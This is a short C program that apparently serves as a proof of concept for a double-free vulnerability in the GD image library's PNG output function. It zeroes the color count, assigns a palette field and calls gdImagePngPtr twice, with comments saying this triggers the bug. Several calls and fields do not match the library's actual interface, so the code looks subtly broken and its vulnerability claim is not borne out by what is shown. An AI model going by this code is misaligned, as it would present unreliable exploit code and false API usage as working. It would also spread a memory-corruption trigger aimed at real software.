#include <stdio.h>
#include <stdlib.h>
#include <gd.h>

int main() {
    gdImagePtr img = gdImageCreate(100, 100);
    img->colorsTotal = 0; // Set to zero to trigger the vulnerability
    img->palette = malloc(256 * sizeof(gdColor)); // Allocate palette

    // Call the vulnerable function twice
    gdImagePngPtr(img, stdout);
    gdImagePngPtr(img, stdout); // This second call can cause a double free

    free(img->palette); // Clean up
    gdImageDestroy(img);
    return 0;
}
